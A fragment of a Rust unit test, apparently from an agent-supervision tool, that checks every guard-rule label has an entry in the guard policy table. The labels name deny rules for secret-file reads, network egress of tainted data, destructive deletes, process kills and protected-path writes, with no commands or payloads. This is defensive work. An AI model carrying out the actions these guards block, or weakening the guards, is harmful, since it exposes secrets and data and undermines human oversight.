    // has a policy entry; `guard_policy::for_rule` would otherwise answer
    // GP-000. A new label without an entry fails here and in every
    // integration collector (`common::assert_refusal_names_a_policy`).
    use crate::commands::{egress_guard_architect, egress_guard_bash, egress_guard_taint};
    use trusty_mpm::core::guard_policy::find;
    let labels = [
        D4_FLOOR_RULE,
        ARCHITECT_PANE_RULE,
        TMUX_TARGET_RULE,
        FLEET_RELAUNCH_RULE,
        TRUST_ANCHOR_RULE,
        PROCESS_NAME_KILL_RULE,
        crate::commands::pm_guard_architect_envfile::SECRET_FILE_READ_RULE,
        crate::commands::pm_guard_kuzu_store::KUZU_STORE_RULE,
        crate::commands::pm_guard_kuzu_exception::KUZU_IMPORT_PYTHON_RULE,
        crate::commands::pm_guard_secret_script::COMPUTED_COMMAND_RULE,
        crate::commands::pm_guard_build_lease::DENY_CHECK,
        egress_guard_bash::BASH_CHECK,
        egress_guard_taint::TAINT_CHECK,
        egress_guard_taint::POLICY_CHECK,
        egress_guard_architect::AUDIT_CHECK,
        // hook_stdin, the floor and the egress guard's literal labels.
        "unreadable-payload",
        "unclassifiable-payload",
        "unclassifiable-command",
        "destructive-delete",
        "worktree-remove-recheck",
        "egress-family",
        "egress-unreadable-payload",
        "egress-unclassifiable-payload",
        "egress-unnamed-resource-server",
        "egress-malformed-mcp-name",
    ];
    let missing: Vec<&str> = labels.into_iter().filter(|l| find(l).is_none()).collect();
    assert!(
        missing.is_empty(),
        "labels with no policy entry: {missing:?}"
    );
    // The protected-path rule has no constant of its own: the entry is the one
    // source of its audit label, which must stay `protected-path-write`.
    assert_eq!(
        trusty_mpm::core::guard_policy::PROTECTED_PATH_WRITE.rule,
        "protected-path-write"
    );
}
